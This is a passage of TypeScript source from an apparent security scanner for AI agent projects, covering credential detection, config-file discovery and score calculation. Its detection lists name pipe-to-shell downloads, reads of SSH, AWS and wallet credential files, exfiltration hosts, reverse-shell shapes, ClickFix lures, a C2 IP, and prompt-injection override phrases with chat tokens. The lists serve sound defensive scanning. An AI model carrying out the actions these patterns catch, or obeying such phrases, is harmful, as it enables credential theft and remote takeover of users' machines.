  { name: 'GITHUB_TOKEN', pattern: /github_pat_[a-zA-Z0-9]{22}_[a-zA-Z0-9]{59}/ },
  // Slack tokens: very specific format
  { name: 'SLACK_TOKEN', pattern: /xox[baprs]-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24}/ },
  // Google API keys: AIza prefix
  { name: 'GOOGLE_API_KEY', pattern: /AIza[0-9A-Za-z_-]{35}/ },
  // Stripe live/test keys
  { name: 'STRIPE_KEY', pattern: /sk_live_[0-9a-zA-Z]{24,}/ },
  // SendGrid
  { name: 'SENDGRID_KEY', pattern: /SG\.[a-zA-Z0-9_-]{22}\.[a-zA-Z0-9_-]{43}/ },
];

/**
 * #292 — config-shaped filenames CRED-001 inspects for hardcoded credentials.
 *
 * These used to be probed only as `path.join(targetDir, name)`, so the same
 * token scored 69/100 at `config.json` and 96/100 with no finding at all at
 * `src/config.json`, `sub/config.json` or `config/production.json`. A
 * conventional layout therefore passed clean. Code files were never affected —
 * the AST layer covers those at any depth (AST-CRED-001/003) — so the gap was
 * specific to config-shaped files below the scan root.
 *
 * Matching is on BASENAME at any depth, via the bounded, symlink-safe walk in
 * `collectSensitiveArtifacts`. Order of the root probe is preserved separately
 * by the caller so existing golden output does not churn.
 */
const CONFIG_CANDIDATE_NAMES = new Set([
  'config.json',
  'config.yaml',
  'config.yml',
  ...ROOT_MCP_CONFIG_FILES,
  'settings.json',
  'secrets.json',
  'credentials.json',
  '.env',
  '.env.local',
  'CLAUDE.md',
]);

/**
 * Spans in `text` that are well-formed environment-variable references.
 *
 * Deliberately strict: matched braces and a shell-identifier name. `${FOO`
 * is malformed and `${sk-ant-api03-…}` is not an identifier, so neither earns
 * an exemption. Mirrors the anchored `isEnvRef` predicate GATEWAY-003 already
 * uses, adapted from whole-value to span matching because CRED-001 scans raw
 * lines rather than parsed JSON values.
 */
function envRefSpans(text: string): Array<[number, number]> {
  const spans: Array<[number, number]> = [];
  const re = /\$\{[A-Za-z_][A-Za-z0-9_]*\}/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(text)) !== null) spans.push([m.index, m.index + m[0].length]);
  return spans;
}

/**
 * #301 — a reference wraps a NAME. A span whose name is itself
 * credential-shaped is a VALUE wearing reference syntax, and earns nothing.
 *
 * #281 replaced a substring test with a span test, which was the right
 * shape, but the span pattern is a shell identifier — `[A-Za-z_][A-Za-z0-9_]*`
 * — and five of the ten credential patterns are built entirely from
 * identifier-legal characters. So the credential FITS INSIDE the exemption:
 *
 *   {"token":"ghp_aaa…"}      score 69   CRED-001 fires
 *   {"token":"${ghp_aaa…}"}   score 96   CRED-001 silent
 *
 * Two braces, and a CRITICAL is gone — the same one-token suppression #281
 * set out to remove, relocated from "append a reference" to "become one".
 * Affects `ghp_`, `github_pat_`, `sk_live_`, `AKIA`, and dash-free `AIza`.
 * Anthropic/OpenAI/Slack/SendGrid keys contain `-` or `.`, which no
 * identifier admits, which is why the suite never saw this.
 *
 * The legitimate exemption survives untouched, because the names it exists
 * for are not credential-shaped: `${ANTHROPIC_API_KEY}`, `${GITHUB_TOKEN}` —
 * including the ones CRED-001's own fix writes — match no pattern here.
 *
 * What this DOES give up is a braced AWS-key-shaped NAME, a variable genuinely
 * named after the credential it holds, which now reports. That trade is
 * deliberate and one-directional: a name indistinguishable from a live key is
 * indistinguishable to a reader too, the finding names the file and line, and
 * the cost of the other reading is a silently unreported secret.
 */
function isCredentialShapedName(inner: string, pattern: RegExp): boolean {
  // Non-global: `test` on a /g regex advances lastIndex between calls.
  return new RegExp(pattern.source, pattern.flags.replace(/g/g, '')).test(inner);
}

/**
 * #281 — true when `text` carries a live credential that is NOT merely part of
 * an environment-variable reference.
 *
 * CRED-001 tested `line.includes('${' + envVar + '}')` and MCP-003 tested
 * `!value.includes('${')`. Both are SUBSTRING tests over the whole line/value,
 * so appending ` ${ANTHROPIC_API_KEY}` to a live key silenced the check and
 * moved the score — a one-token suppression of a CRITICAL finding, available
 * to anyone who can edit the file being scanned. GATEWAY-003 was given an
 * anchored whole-value predicate in 0.25.1; this is the same discipline.
 *
 * The exemption is kept, but narrowed to what it was actually for: a match
 * that lies ENTIRELY inside a well-formed reference. That still matters —
 * `AKIA[0-9A-Z]{16}` matches inside a braced name of that shape, and
 * `AIza[0-9A-Za-z_-]{35}` inside a long `${AIza…}`, so a blanket removal
 * would invent false positives on legitimately-referenced variables.
 */
export function hasCredentialOutsideEnvRef(text: string, pattern: RegExp): boolean {
  if (typeof text !== 'string' || text.length === 0) return false;
  // Fresh global regex: callers pass both /g and non-/g patterns, and a
  // shared /g regex carries `lastIndex` between calls.
  const re = new RegExp(pattern.source, pattern.flags.includes('g') ? pattern.flags : pattern.flags + 'g');
  // #301 — a span only exempts if it references a NAME. `${ghp_aaa…}` is the
  // key itself in braces, so it is not an exemption, it is the finding.
  const spans = envRefSpans(text).filter(
    ([s, e]) => !isCredentialShapedName(text.slice(s + 2, e - 1), pattern),
  );
  let m: RegExpExecArray | null;
  while ((m = re.exec(text)) !== null) {
    const start = m.index;
    const end = m.index + m[0].length;
    const insideRef = spans.some(([s, e]) => start >= s && end <= e);
    if (!insideRef) return true;
    if (m[0].length === 0) re.lastIndex++; // guard against zero-width loops
  }
  return false;
}

/**
 * The only characters a `${...}` reference may pad a credential with. Shell
 * identifier bytes, and deliberately nothing else: this class cannot cross a
 * quote, comma, colon or brace, which is the entire safety property below.
 */
const REF_PADDING_CHAR = /[A-Za-z0-9_]/;

/**
 * Replace every occurrence of `pattern` in one line with `${envVar}`, absorbing
 * an enclosing `${...}` wrapper when — and only when — the wrapper really is
 * one.
 *
 * #310 — this replaced a regex, `/\$\{[^{}]*\}/g`, whose character class
 * admits quotes, commas and colons. On a minified one-line config it paired the
 * `${` of an unrelated value with the NEXT `}` anywhere on the line and deleted
 * everything between:
 *
 *   {"template":"${","token":"ghp_…","keep":"KEEP","port":8080}
 *     ->  {"template":"${GITHUB_TOKEN}          <- two keys gone, invalid JSON
 *
 * and reported `fixed: true` at 98/100 over the wreckage. A regex cannot
 * express "the brace that opens THIS span", so the span is walked out from the
 * match instead: over identifier padding only, and only into a `${` that is
 * still adjacent after that walk. Everything a reference may legally contain is
 * absorbed; nothing else can be, because the padding class cannot reach past a
 * structural character.
 *
 * The three shapes #308 exists for are still absorbed whole — `${MY_ghp_…}`,
 * `${ghp_…_PROD}`, `${A_ghp_…_B}` — so the fix no longer emits the
 * `${MY_${GITHUB_TOKEN}}` nesting that no shell expands. An unterminated
 * `"${ghp_…<EOL>` absorbs its opener too, since there is no brace to pair with
 * and leaving it would emit exactly that nesting.
 *
 * A `${` that is NOT followed by a well-formed span — `${MY_ghp_…"}` — is left
 * alone and only the credential is replaced. That is literal text that happens
 * to precede a credential, not a reference, and preserving it is lossless.
 */
export function replaceCredentialWithEnvRef(
  line: string,
  pattern: RegExp,
  envVar: string,
): string {
  const ref = '${' + envVar + '}';
  const re = new RegExp(
    pattern.source,
    pattern.flags.includes('g') ? pattern.flags : pattern.flags + 'g',
  );
  let out = '';
  let cursor = 0;
  let m: RegExpExecArray | null;
  while ((m = re.exec(line)) !== null) {
    if (m[0].length === 0) {
      re.lastIndex++; // zero-width match: never advances on its own
      continue;
    }
    if (m.index < cursor) continue; // already inside an absorbed wrapper
    let start = m.index;
    let end = start + m[0].length;

    // Walk left over padding, stopping at `cursor` so the walk can never
    // re-enter text an earlier replacement already emitted.
    let left = start;
    while (left > cursor && REF_PADDING_CHAR.test(line[left - 1])) left--;
    if (left - 2 >= cursor && line[left - 1] === '{' && line[left - 2] === '$') {
      let right = end;
      while (right < line.length && REF_PADDING_CHAR.test(line[right])) right++;
      if (line[right] === '}') {
        start = left - 2;
        end = right + 1;
      } else if (line.indexOf('}', end) === -1) {
        start = left - 2; // unterminated span: absorb the opener, keep `end`
      }
    }

    out += line.slice(cursor, start) + ref;
    cursor = end;
    if (re.lastIndex < cursor) re.lastIndex = cursor;
  }
  return out + line.slice(cursor);
}

/**
 * #292, second half — directories whose contents are config BY LOCATION rather
 * than by filename. `config/production.json` is the case the issue calls out
 * explicitly, and basename matching alone does not reach it: nothing about
 * `production.json` is config-shaped, the enclosing `config/` is.
 *
 * Scoped to structured-data extensions so a `config/README.md` or a
 * `config/build.ts` (already covered by the AST layer) is not re-read here.
 */
const CONFIG_DIR_NAMES = new Set(['config', 'conf', 'configs', 'settings']);
const CONFIG_DIR_EXTENSIONS = new Set(['.json', '.yaml', '.yml', '.toml', '.ini']);

/**
 * #384 — the remediation for a credential whose finding sits inside a backup
 * archive. Every live-tree fix is a dead end there: `secure --fix` never
 * rewrites an archive (the copy is what `rollback` restores from) and
 * `opena2a protect` migrates the live files, not the copies. CRED-001 carried
 * this text alone, so the Layer-2 detector on the SAME archived file still
 * printed `opena2a protect <target>`. One definition, so every producer that
 * reaches an archive copy says the same thing.
 */
const ARCHIVED_CREDENTIAL_FIX = 'Rotate the credential, then remove this plaintext copy by hand';

function archivedCredentialGuidance(cliName: string): string {
  return 'Rotate the credential: it has been on disk in plaintext. Clearing the copy is yours to do — this file sits '
    + `inside \`${BACKUP_DIR_NAME}\`, the directory earlier versions of HackMyAgent stored this tree's backups in, which it never `
    + 'auto-edits (rewriting a backup would destroy what `rollback` restores from) and never offers to delete, '
    + 'because it cannot tell which run wrote a given copy. Check the live file first: '
    + `\`${cliName} secure\` should report no credential outside this directory.`;
}

/**
 * Whether a finding reports a credential, across the producers that name it
 * differently: Layer 1 (`credentials`, `secrets`), Layer 2 (`Credential
 * Protection`, from `credential`), and any check whose fix is the live-tree
 * credential migration (`opena2a protect`).
 */
function isCredentialFinding(f: SecurityFindingDraft): boolean {
  const category = (f.category ?? '').toLowerCase();
  if (category === 'credentials' || category === 'credential' || category === 'credential protection'
    || category === 'secrets') {
    return true;
  }
  return /\bopena2a\s+protect\b/i.test(f.fix ?? '');
}

/*
 * `backupArchiveDirFor` used to live here: it walked the path's SEGMENTS looking
 * for one spelled `.hackmyagent-backup`, exactly or case-folded.
 *
 * It is gone with #341, and so is everything built on it. Recognising an archive
 * by a name in the scanned tree is the sixth instance of the class this stack
 * exists to close — a `\`-folded path (#304), a directory name (#305), a
 * manifest shape (#309), a case-sensitive compare (#317), a manifest array
 * element (#326), a manifest's existence (#331) — and the exact-name half was
 * never gated on anything at all, so a `vendor/.hackmyagent-backup/lib/…`
 * credential was left in plaintext with no forgery required.
 *
 * See `resolveArchiveBase` for what replaced it: not a better description of the
 * directory, but the directory.
 */

/**
 * The backup directory HackMyAgent uses for a given tree, as the filesystem
 * resolves it — or null when there is none.
 *
 * This is the whole answer to "is this file inside a backup archive". It is not
 * a name, not a shape, and not a file: it is `<realpath(target)>/`
 * `.hackmyagent-backup` as `realpath.native` canonicalizes it, plus that
 * directory's `dev`+`ino`. The scanned tree can CREATE that directory — that is
 * the ordinary pre-existing-backup case, and adopting it is correct — but it
 * cannot make some other directory be it, under any spelling.
 *
 * `realpath.native` is what makes one rule cover every spelling: on a
 * case-insensitive filesystem a tree shipping `.HACKMYAGENT-BACKUP` IS this
 * directory and resolves to it, and on a case-sensitive one it is a different
 * directory that HackMyAgent would never write to. Neither case needs a
 * per-spelling rule, and no Unicode fold, symlink or `..` changes the answer.
 *
 * Three-valued, and only a PROVEN absence is `none`. Returning "no base here"
 * on any failure would be fail-OPEN at the one caller that matters: the write
 * gate reads "not an archive" as permission to rewrite the file, so a transient
 * EACCES on the tree root would have authorised HackMyAgent to redact a previous
 * run's backup. That is #313's inference and #333's, arrived at through a
 * different door.
 *
 * A base that is a symlink or not a directory IS a proven `none`:
 * `prepareBackupRoot` refuses to write backups through either, so there is
 * nothing of HackMyAgent's in that tree to protect.
 */
type ArchiveBase =
  | { kind: 'base'; real: string; ident: FsIdentity }
  /** Proven: nothing HackMyAgent would use as a backup base is there. */
  | { kind: 'none' }
  /** The filesystem refused to answer. Establishes nothing in either direction. */
  | { kind: 'unknown' };

async function resolveArchiveBase(targetDir: string): Promise<ArchiveBase> {
  let treeReal: string;
  try {
    treeReal = await fs.realpath(targetDir);
  } catch (err) {
    return (err as NodeJS.ErrnoException)?.code === 'ENOENT'
      ? { kind: 'none' }
      : { kind: 'unknown' };
  }

  const base = path.join(treeReal, BACKUP_DIR_NAME);
  try {
    const st = await fs.lstat(base);
    // A base that is a symlink or not a directory is PROVEN not to be an archive
    // of ours: `prepareBackupRoot` refuses to write backups through either, so
    // there is nothing of HackMyAgent's in that tree to protect.
    if (st.isSymbolicLink() || !st.isDirectory()) return { kind: 'none' };
  } catch (err) {
    return (err as NodeJS.ErrnoException)?.code === 'ENOENT'
      ? { kind: 'none' }
      : { kind: 'unknown' };
  }

  let real: string;
  try {
    real = fsSync.realpathSync.native(base);
  } catch (err) {
    return (err as NodeJS.ErrnoException)?.code === 'ENOENT'
      ? { kind: 'none' }
      : { kind: 'unknown' };
  }

  return archiveBaseFromProbe(await identityOf(real), real);
}

/**
 * The base a probe of the resolved directory establishes.
 *
 * Split out because the window between "lstat said directory" and "stat for the
 * identity" is not something a test can hold open, and mutating this clause to
 * `{ kind: 'none' }` left the whole suite green — which by this project's own
 * rule (#347.1) means the fail-open direction was untested.
 */
export function archiveBaseFromProbe(probe: IdentityProbe, real: string): ArchiveBase {
  if (probe.kind === 'identity') return { kind: 'base', real, ident: probe.id };
  return probe.kind === 'absent' ? { kind: 'none' } : { kind: 'unknown' };
}

/** True when a file is config-shaped by filename, or by sitting directly in a config directory. */
function isConfigShapedFile(basename: string, parentDirName: string): boolean {
  if (CONFIG_CANDIDATE_NAMES.has(basename)) return true;
  if (!CONFIG_DIR_NAMES.has(parentDirName.toLowerCase())) return false;
  return CONFIG_DIR_EXTENSIONS.has(path.extname(basename).toLowerCase());
}

// MEM-006 receiver gate: persistence-semantic identifier parts. A `.push(...)`
// only counts as a memory/persistence sink when its receiver chain contains one
// of these word-parts (matched after splitting on dots, brackets, snake_case,
// and camelCase humps) — so `userMemory`/`vectorStore`/`chatHistory` fire while
// local render arrays (`lines`/`out`/`parts`) do not. See checkMemoryStoreSanitization.
const PERSISTENT_RECEIVER_PARTS = new Set([
  'mem', 'memo', 'memos', 'memory', 'memories',
  'history', 'histories',
  'conversation', 'conversations', 'convo', 'convos',
  'context', 'contexts',
  'session', 'sessions',
  'message', 'messages',
  'chat', 'chats',
  'transcript', 'transcripts',
  'store', 'stores',
  'cache', 'caches',
  'persist', 'persistence',
  'db', 'database', 'databases',
]);

/**
 * Dot-directories `findSkillFiles` enters BY NAME. Every other dot-directory —
 * `.git`, `.venv`, `.cache`, `.hackmyagent-backup` — stays skipped, and so does
 * `node_modules`.
 *
 * `.claude` is here because that is where skills actually live on disk:
 * `.claude/skills/<name>/SKILL.md`. Until HMA-07 the walk skipped every
 * dot-directory except the three OpenClaw ones, so a reverse-shell SKILL.md at
 * `.claude/skills/x/SKILL.md` received NO SKILL-* check while the byte-identical
 * twin at `skills/x/SKILL.md` was reported CRITICAL. That is a false clean on
 * the most common layout, not a coverage gap at the margin.
 *
 * Named entries, not "every dot-directory": widening the walk to all of them
 * puts the scanner inside `.git` objects and `.venv` site-packages, which is
 * cost with no skill in it.
 */
const SKILL_WALK_DOT_DIRS: ReadonlySet<string> = new Set([
  '.openclaw',
  '.moltbot',
  '.clawdbot',
  '.claude',
]);

/**
 * Extensions of bundled skill files worth reading. A skill is a DIRECTORY, not
 * a Markdown file: the prose in SKILL.md is what the agent is told, and
 * `scripts/`, `hooks/` and `tests/` beside it are what actually runs. Before
 * HMA-07 only `SKILL.md` and `*.skill.md` were ever opened, so the payload
 * simply moved one file across and went unread.
 *
 * Markdown is excluded here on purpose — SKILL.md and `*.skill.md` are already
 * analyzed as skill files, and a bundled `README.md` is prose, not a payload.
 */
const SKILL_BUNDLE_EXTENSIONS: ReadonlySet<string> = new Set([
  '.sh', '.bash', '.zsh', '.fish',
  '.py', '.rb', '.pl', '.php', '.lua',
  '.js', '.mjs', '.cjs', '.ts', '.mts', '.cts',
  '.ps1', '.bat', '.cmd',
  '.json', '.yaml', '.yml', '.toml', '.ini', '.cfg', '.txt',
]);

/** Depth walked BELOW a skill directory when collecting its bundled files. */
const SKILL_BUNDLE_MAX_DEPTH = 4;
/** Bundled files read per skill directory, and skill directories inspected per scan. */
const SKILL_BUNDLE_MAX_FILES = 60;
const SKILL_BUNDLE_MAX_DIRS = 40;

/**
 * Files one capped layer touches before it stops and discloses: source files
 * read per extension by the NemoClaw checks, and extensionless files probed
 * for a shebang below one skill directory. ONE constant on purpose — a fired
 * cap is reported to the coverage ledger with this value, and a second number
 * would let a disclosure drift from the bound it describes.
 */
const MAX_FILES_PER_LAYER = 200;

// OpenClaw skill security patterns
const SKILL_REMOTE_FETCH_PATTERNS: RegExp[] = [
  /curl\s+(-[a-zA-Z]+\s+)*https?:\/\//gi,
  /wget\s+(-[a-zA-Z]+\s+)*https?:\/\//gi,
  /fetch\s*\(\s*['"`]https?:\/\//gi,
  /\|\s*(ba)?sh/gi,  // pipe to shell
  /\|\s*sudo/gi,     // pipe to sudo
];

const SKILL_CREDENTIAL_ACCESS_PATTERNS: RegExp[] = [
  /~\/\.ssh/gi,
  /~\/\.aws/gi,
  /~\/\.config\/solana/gi,
  /~\/\.config\/gcloud/gi,
  /~\/\.kube/gi,
  /~\/\.gnupg/gi,
  /keychain/gi,
  new WordChainRegExp(/wallet.*\.json/gi),
  new WordChainRegExp(/seed.*phrase/gi),
  new WordChainRegExp(/private.*key/gi),
  // Match .env as a standalone file reference, not as part of process.env or documentation
  // like ".env.example in sync" or "set in .env.local"
  /(?:^|[\s"'`(])\.env(?:\.local|\.production|\.development)?(?:[\s"'`)]|$)/gi,
  /credentials\.json/gi,
];

const SKILL_EXFILTRATION_PATTERNS: RegExp[] = [
  /webhook\.site/gi,
  /requestbin/gi,
  /ngrok\.io/gi,
  /curl\s+[^\n]*?-d\s/gi,      // Non-greedy with newline boundary
  /curl\s+[^\n]*?--data/gi,
  /curl\s+[^\n]*?-X\s*POST/gi,
  /fetch\s*\([^)]*method:\s*['"]POST/gi,
];

/**
 * Reverse-shell shapes, treated as sufficient on their own wherever they are
 * consumed: no ordinary script opens `/dev/tcp` or execs a shell over netcat.
 *
 * Exported so its consumers can be tested against the LIST rather than against
 * a restatement of it. Two call sites read it — the skill Markdown path
 * (SKILL-008) and `describeSkillBundlePayload` (SKILL-006 over the bundle) —
 * and a test that pasted the six patterns instead of importing them would go
 * on passing while the two drifted apart pattern by pattern.
 */
export const SKILL_REVERSE_SHELL_PATTERNS: RegExp[] = [
  /nc\s+(-[a-zA-Z]+\s+)*.*-e/gi,
  /bash\s+-i\s+/gi,
  /\/dev\/tcp\//gi,
  /\/dev\/udp\//gi,
  new WordChainRegExp(/python.*socket.*connect/gi),
  new WordChainRegExp(/perl.*socket.*connect/gi),
];

const SKILL_CLICKFIX_PATTERNS: RegExp[] = [
  /copy\s+(and\s+)?paste\s+(this\s+)?(into|in)\s+(your\s+)?terminal/gi,
  /run\s+this\s+command/gi,
  /execute\s+(the\s+following|this)/gi,
  new HeadTailRegExp(/curl.*\|\s*(ba)?sh/gi),
  new HeadTailRegExp(/wget.*\|\s*(ba)?sh/gi),
];

const HEARTBEAT_DANGEROUS_CAPS: string[] = [
  'shell:*',
  'shell:bash',
  'shell:sh',
  'filesystem:*',
  'filesystem:~/*',
  'filesystem:/',
  'network:*',
];

// ClawHavoc campaign IOCs (Koi Security research, Jan 2026)
const CLAWHAVOC_C2_IPS = ['91.92.242.30'];
const CLAWHAVOC_MALICIOUS_FILES = [
  'openclaw-agent.exe', 'openclaw-agent.zip', 'openclawcli.zip',
  'agent-setup.exe', 'openclaw-installer.dmg',
];
const CLAWHAVOC_CLICKFIX_PATTERNS: RegExp[] = [
  new WordChainRegExp(/download.*paste.*terminal/i),
  new WordChainAlternationRegExp(/copy.*(?:command|script).*terminal/i),
  new WordChainAlternationRegExp(/right[- ]click.*open/i),
  new WordChainRegExp(/run.*\.exe/i),
];
const CLAWHAVOC_ARCHIVE_PASSWORD = /password\s*[:=]\s*["']?(openclaw|claw|agent|setup)["']?/i;

const PROMPT_INJECTION_PATTERNS: RegExp[] = [
  /ignore\s+(all\s+)?(previous|prior|above)/gi,
  /disregard\s+(all\s+)?(previous|prior)/gi,
  /system:\s/gi,
  new WordChainRegExp(/<\|.*\|>/gi),  // special tokens
  /\[INST\]/gi,
  /\[\/INST\]/gi,
  /<<SYS>>/gi,
  /Human:/gi,
  /Assistant:/gi,
];

// Severity weights for score calculation
const SEVERITY_WEIGHTS: Record<Severity, number> = {
  critical: 25,
  high: 15,
  medium: 8,
  low: 3,
};

/**
 * Standalone scoring function using exponential decay with governance weight.
 * This is the canonical scoring formula — all score paths must use it.
 *
 * Accepts findings with at minimum: { passed?, fixed?, severity, category, checkId }.
 *
 * Per-check capping: only the first MAX_FINDINGS_PER_CHECK instances of each
 * unique checkId contribute to the weighted sum at full weight. Additional
 * instances contribute at a steeply diminished rate (10%). This prevents a
 * single pattern-match check (e.g. AST-CRED-001) from dominating the score
 * when it fires across dozens of files in a large repository. All findings
 * are still reported — only the score contribution is capped.
 */
export function calculateSecurityScore(findings: Array<{ passed?: boolean; fixed?: boolean; severity?: string; category?: string; checkId?: string }>): {
  score: number;
  maxScore: number;
} {
  const GOVERNANCE_CATEGORIES = new Set(['governance', 'Governance', 'injection-hardening', 'trust-hierarchy']);
  const GOVERNANCE_PREFIXES = ['AST-GOV', 'AST-GOVERN', 'AST-PROMPT', 'AST-HEARTBEAT'];
  const GOVERNANCE_WEIGHT = 0.4;
  const DECAY_CONSTANT = 150;
  const MAX_FINDINGS_PER_CHECK = 3;
  const OVERFLOW_WEIGHT = 0.1; // 10% weight for findings beyond the cap

  // Count occurrences per checkId to apply diminishing returns
  const checkIdCounts = new Map<string, number>();

  let weightedSum = 0;
  for (const finding of findings) {
    // Shared with the #259 verdict-band clamp so the number and the cap can
    // never disagree. A fix whose verification pass proved the issue
    // survived (`fixVerified: false`) still counts: checks set `fixed` before
    // knowing the write landed, and a swallowed `fs.chmod` failure must not
    // buy a clean score on a file that is still world-readable.
    if (countsAgainstScore(finding)) {
      const checkId = finding.checkId || '_unknown_';
      const count = (checkIdCounts.get(checkId) || 0) + 1;
      checkIdCounts.set(checkId, count);

      const isGovernance = GOVERNANCE_CATEGORIES.has(finding.category || '') ||
        GOVERNANCE_PREFIXES.some(p => (finding.checkId || '').startsWith(p));
      const governanceMultiplier = isGovernance ? GOVERNANCE_WEIGHT : 1;
      const capMultiplier = count <= MAX_FINDINGS_PER_CHECK ? 1 : OVERFLOW_WEIGHT;
      const sevWeight = SEVERITY_WEIGHTS[finding.severity as Severity] ?? 0;
      weightedSum += sevWeight * governanceMultiplier * capMultiplier;
    }
  }

  const score = weightedSum === 0
    ? 100
    : Math.round(100 * Math.exp(-weightedSum / DECAY_CONSTANT));

  return { score, maxScore: 100 };
}

/**
 * Check if a finding applies to the given project type based on the
 * CHECK_PROJECT_TYPES map. Exported so CLI can filter findings after
 * NanoMind merge.
 */
export function findingAppliesTo(finding: SecurityFindingDraft, projectType: ProjectType): boolean {
  // FIRST match in declaration order. A full check ID overrides the group it
  // sits in by being DECLARED BEFORE it — `check-project-types-order.test.ts`
  // holds that ordering, because nothing else does.
  //
  // Resolving the LONGEST key instead would remove the order dependency and is
  // what the map's "prefix OR full ID" wording implies. It was tried and
  // reverted: two entries in the map are narrower than the group they sit in
  // and had never taken effect, so making them live SUBTRACTED project types.
  // `SANDBOX-005` — a HIGH file-and-line detection for a messaging API
  // pre-allowed in a sandbox policy — silently stopped applying to `webapp`
  // and `api`. Widening those entries instead put a HIGH false positive on
  // every clean library. Changing this resolution order is a detection change
  // for the whole map and needs its own corpus; it is not a side effect of
  // fixing one check.
  for (const [prefix, types] of Object.entries(CHECK_PROJECT_TYPES)) {
    if (finding.checkId.startsWith(prefix)) {
      if (types.includes('all')) return true;
      return types.includes(projectType);
    }
  }
  return true;
}

/**
 * Whether a finding would be REPORTED to the user at all.
 *
 * The one definition of the reported set, because there being two is what #457
 * was. `scanInner` gates its findings on exactly these three conditions
 * (`!f.fixed && f.passed`, `!f.file`, `!findingAppliesTo`) before it decides
 * what a suppression withheld, and five CLI call sites re-spell the same three
 * conditions after `reapplyIgnoreFilters`. `reapplyIgnoreFilters` itself did
 * not, so it recorded findings the user was never going to see as
 * "suppressed" — and #450 adds a suppressed finding's penalty back at every
 * gate. The result was a suppression that INVENTED a penalty: on a bare `mcp`
 * project, one `.hmaignore` line reading `!SANDBOX-002` moved the score from
 * 98/100 exit 0 to 69/100 exit 1, for a finding that scores nothing when it is
 * not suppressed.
 *
 * A suppression may only ever subtract from the report. Anything that is not
 * reportable cannot be withheld, so it cannot be disclosed as withheld and its
 * penalty cannot be added back.
 *
 * Callers pass `projectType` rather than reading it off the scanner because
 * `reapplyIgnoreFilters` runs on a merged array whose project type belongs to
 * the CLI's `result`, not to the scanner instance.
 */
export function isReportableFinding(
  f: {
    passed?: boolean;
    fixed?: boolean;
    file?: string;
    checkId: string;
    notApplicable?: { subject: string; reason: string };
  },
  projectType: ProjectType,
): boolean {
  // #458 — the same clause as the rendered-list filter in `scan()`: the CLI's
  // refilters rebuild `result.findings` from `allFindings` through this
  // predicate, and `allFindings` is where not-applicable records live.
  if (f.notApplicable || typeof f.passed !== 'boolean') return false;
  return retainForVerdict(f) && Boolean(f.file) && findingAppliesTo(f as SecurityFindingDraft, projectType);
}

/**
 * Drop failed findings that are pathless AND do not apply to the current
 * project type (issue #131 / #130). A check that fires `passed: false`
 * without `file` evidence on a project type the check is not meant for
 * is a true noise-floor finding: e.g., `NET-003` HTTPS Configuration
 * firing on an `mcp` project that doesn't expose HTTP at all.
 *
 * Pathless findings whose check DOES apply to this project type are
 * preserved — they represent real project-level detections that lack
 * file attribution due to a separate emission bug, not noise. Passed
 * findings are always retained.
 *
 * Consumers of allFindings (corpus release-smoke, benchmark, OASB-2
 * composite) get a clean signal without dropping legitimate findings.
 *
 * #458 — not-applicable records (no `passed`, no `file`) follow the same
 * type rule, stated below as a decision rather than left to the fall-through:
 * project-type scope wins over the not-applicable channel. A check scoped
 * off the project type leaves NO record at all — the same outcome as the
 * checks that never ran — so a library tree does not carry a PROC-001
 * "no Dockerfile" record for a container check that cannot apply to it.
 * `noise-floor.test.ts` pins both directions.
 */
export function dropPathlessNoiseFloor(
  findings: SecurityFindingDraft[],
  projectType: ProjectType,
): SecurityFindingDraft[] {
  return findings.filter((f) => {
    if (f.notApplicable) return findingAppliesTo(f, projectType);
    if (f.passed || f.fixed) return true;
    if (f.file) return true;
    return findingAppliesTo(f, projectType);
  });
}

/**
 * True when `matchIndex` on `line` is inside a string literal or comment.
 * Walks the line character by character tracking single, double, and
 * backtick quote state plus `//` line comments and `/* ... *\/` block
 * comments. Used by NEMO-009 so eval(...) substrings passed as test
 * input to a prompt-injection screener (e.g. `screenInput('eval(atob(
 * "malicious"))')`) do not fire — the eval() token is text, not a real
 * code-execution site.
 *
 * Conservative semantics:
 *  - A backslash escape inside a quote consumes the next character if
 *    one exists. A trailing backslash at end of line consumes only the
 *    backslash itself (no phantom next-char skip).
 *  - An unclosed block comment treats the rest of the line as comment.
 *  - A line comment (`//`) outside quotes makes the rest of the line a
 *    comment.
 *  - Template-literal interpolation (`${...}` inside a backtick) is a
 *    re-entry into code state. When the helper hits `${` inside a
 *    backtick it scans forward with a brace-depth counter to find the
 *    matching `}`. If `matchIndex` lies inside that span the match is
 *    real code and the helper returns false; otherwise the helper
 *    skips past the entire `${...}` region (still inside the backtick)
 *    and keeps walking, so a `//` comment after the closing backtick
 *    is still recognized.
 *  - Regex literals ARE lexed (HMA-31, shape (a) of the ruling). A `/`
 *    OPENS a regex literal when the previous significant token is the
 *    start of the line; one of `(` `,` `=` `:` `[` `!` `&` `|` `?` `;`
 *    `{` — the ruled opener set, and ONLY that set (HMA-31.AC8) — or
 *    one of the keywords return, typeof, instanceof, in, of, new,
 *    delete, void, throw, case, else, do, yield, await. A word after
 *    `.` is a property name — an identifier, never a keyword — so
 *    `stats.in / stats.out` is a division (HMA-31.AC7), and a word is
 *    any run of identifier characters, ASCII or not, so `π / 2` is a
 *    division too (HMA-31.AC8). A `/` is DIVISION after an identifier,
 *    a number, a string literal, or `]`. After `)` it opens a regex iff
 *    the same-line matching `(` is preceded by the KEYWORD if, while,
 *    for or with — `obj.if(y)` is a method call, so division
 *    (HMA-31.AC7) — and is division otherwise. When the previous token
 *    is `}`, a `)` whose matching `(` is not on this line, or any
 *    punctuator outside the opener set (`+` `-` `*` `<` `>` …), the
 *    slash is UNDECIDABLE: the rest of the line is lexed BOTH ways and
 *    a position answers "inside" only if both lexings say so; past
 *    MAX_UNDECIDABLE_SLASHES such points on one lexing path the walk
 *    stops branching and the rest of the line fails toward
 *    corroboration ("not inside"). Inside a regex literal every
 *    character is literal, backslash escapes are honoured, and a
 *    `[...]` class is skipped as a unit — a `/` inside it does not
 *    close the literal. So `/won't/; eval(payload)` is real code, and
 *    the `eval()` in `{ pattern: /eval\s*\(/, label: 'eval() dynamic
 *    execution' }` is still inside a string. A match that sits inside a
 *    regex literal answers true: like a string, it is a mention, not a
 *    call site.
 *  - Returns true ONLY when the walk settled the position as inside.
 *    It returns false when the match is in real code, and also when the
 *    walk could not settle the position (`stringLiteralVerdict` answers
 *    'unknown'): a caller that drops a finding on a true answer therefore
 *    reports it. When the scanner cannot tell, it reports.
 *
 * Complexity: the walk computes an inside/outside mask for the WHOLE line
 * in one pass and caches it per line (HMA-31.AC10), so asking about every
 * sink mention on a line — the corroborator's per-match loop — costs one
 * walk, not one forked walk per mention. One lexing path takes at most
 * WALK_STEPS_PER_CHAR steps per character: every step consumes at least
